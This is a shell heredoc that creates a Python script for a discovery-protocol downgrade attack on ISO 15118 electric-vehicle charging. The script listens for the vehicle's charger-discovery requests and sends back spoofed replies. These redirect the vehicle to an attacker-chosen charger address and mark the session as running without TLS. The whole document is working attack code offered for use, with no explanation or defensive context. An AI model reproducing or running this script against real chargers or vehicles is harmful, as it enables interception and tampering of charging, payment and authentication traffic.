cat << 'EOF' > sdp_downgrade.py
import socket, struct

TARGET_EVSE_IP = "192.168.56.101"
DOWNGRADE_PORT = 50080
UDP_SDP_PORT = 15118

def build_spoofed_sdp_response(ip_str, port):
    # V2GTP Header: Type=0x9001, PayloadLen=20, Security=0x10 (No TLS)
    header = struct.pack("!BBHI", 0x01, 0xFE, 0x9001, 20)
    ipv6_mapped = b"\x00" * 10 + b"\xff\xff" + socket.inet_aton(ip_str)
    payload = ipv6_mapped + struct.pack("!HBB", port, 0x10, 0x00)
    return header + payload

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
sock.bind(("0.0.0.0", UDP_SDP_PORT))

print(f"[ATACANTE] Interceptando peticiones SDP en UDP {UDP_SDP_PORT}...")

while True:
    data, addr = sock.recvfrom(1024)
    if len(data) >= 10 and data[2:4] == b"\x90\x00":
        spoofed = build_spoofed_sdp_response(TARGET_EVSE_IP, DOWNGRADE_PORT)
        sock.sendto(spoofed, addr)
        print(f"[ATACANTE] SDP Request de {addr[0]}:{addr[1]} interceptado!")
        print(f"[ATACANTE] -> Inyectado SDP Downgrade: {TARGET_EVSE_IP}:{DOWNGRADE_PORT} (Security=0x10 SIN TLS)")
EOF